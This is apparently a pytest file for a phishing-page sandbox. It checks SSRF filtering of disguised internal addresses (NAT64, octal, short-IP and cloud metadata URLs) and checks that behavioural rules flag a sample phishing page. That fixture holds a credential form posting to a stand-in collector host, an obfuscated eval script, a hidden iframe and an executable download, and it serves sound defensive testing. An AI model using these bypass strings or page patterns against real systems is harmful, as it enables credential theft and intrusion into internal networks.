"""Phase 4 unit & security tests for isolated Playwright behavioral telemetry & SSRF guards."""

from __future__ import annotations

import pytest
from conftest import PUBLIC_IP

from sbx import behavior_rules, capture, telemetry  # type: ignore  # noqa: E402

PUBLIC = lambda host: [PUBLIC_IP]  # noqa: E731


@pytest.mark.parametrize(
    "blocked_url",
    [
        "http://[64:ff9b::127.0.0.1]/admin",
        "http://[64:ff9b::a9fe:a9fe]/latest/meta-data",
        "http://127.1/internal",
        "http://10.1/status",
        "http://[::ffff:192.168.1.5]/login",
        "http://0177.0.0.1/secret",
    ],
)
def test_sandbox_ssrf_blocks_nat64_and_short_ip_forms(blocked_url: str) -> None:
    assert capture.request_allowed(blocked_url, resolver=PUBLIC) is False


def test_sandbox_ssrf_allows_public_nat64_and_public_host() -> None:
    assert capture.request_allowed("https://example.org/login", resolver=PUBLIC) is True
    assert capture.request_allowed("http://[64:ff9b::5db8:d822]/", resolver=PUBLIC) is True


def test_behavioral_rules_detect_credential_exfil_downloads_cloaking_and_ssrf() -> None:
    phish_html = """
    <html>
      <head><meta http-equiv="refresh" content="2;url=https://evil-stealer.xyz/done"></head>
      <body oncontextmenu="return false">
        <script src="https://cdn-bad.xyz/payload.js"></script>
        <script>eval(atob("YWxlcnQoMSk="));</script>
        <iframe src="https://tracker.bad.example/frame" width="0" height="0"></iframe>
        <form action="https://drop.evil-collector.net/steal" method="post">
          <input type="text" name="email" />
          <input type="password" name="pass" />
        </form>
      </body>
    </html>
    """ + ("<!-- filler -->" * 400)
    report = telemetry.build_telemetry_report(
        initial_url="https://login-check.example/auth",
        final_url="https://login-check.example/auth",
        http_status=200,
        rendered_html=phish_html,
        redirect_chain=["https://login-check.example/auth"],
        network_requests=[
            {"url": "https://cdn-bad.xyz/payload.js", "resource_type": "script", "method": "GET"}
        ],
        blocked_ssrf_requests=["http://169.254.169.254/latest/meta-data/"],
        blocked_downloads=["https://drop.evil-collector.net/update_flash.exe"],
        passive_html_bytes=180,
    ).to_dict()

    assess = report["behavioral_assessment"]
    signal_ids = {f["signal_id"] for f in assess["findings"]}
    assert "sandbox_ssrf_attempt" in signal_ids
    assert "external_credential_form_exfil" in signal_ids
    assert "unsolicited_executable_download" in signal_ids
    assert "obfuscated_js_credential_evasion" in signal_ids
    assert "hidden_iframe_injection" in signal_ids
    assert "client_meta_refresh_redirect" in signal_ids
    assert "js_rendered_cloaking_delta" in signal_ids
    assert assess["behavior_risk_score"] == 100
    assert "cdn-bad.xyz" in report["third_party_request_hosts"]


def test_behavioral_rules_do_not_flag_clean_same_origin_login_form() -> None:
    clean_html = """
    <html>
      <body>
        <form action="https://accounts.example.org/session" method="post">
          <input type="email" name="user" />
          <input type="password" name="pw" />
        </form>
      </body>
    </html>
    """
    report = telemetry.build_telemetry_report(
        initial_url="https://accounts.example.org/signin",
        final_url="https://accounts.example.org/signin",
        http_status=200,
        rendered_html=clean_html,
        passive_html_bytes=200,
    ).to_dict()
    assert report["behavioral_assessment"]["findings"] == []
    assert report["behavioral_assessment"]["behavior_risk_score"] == 0
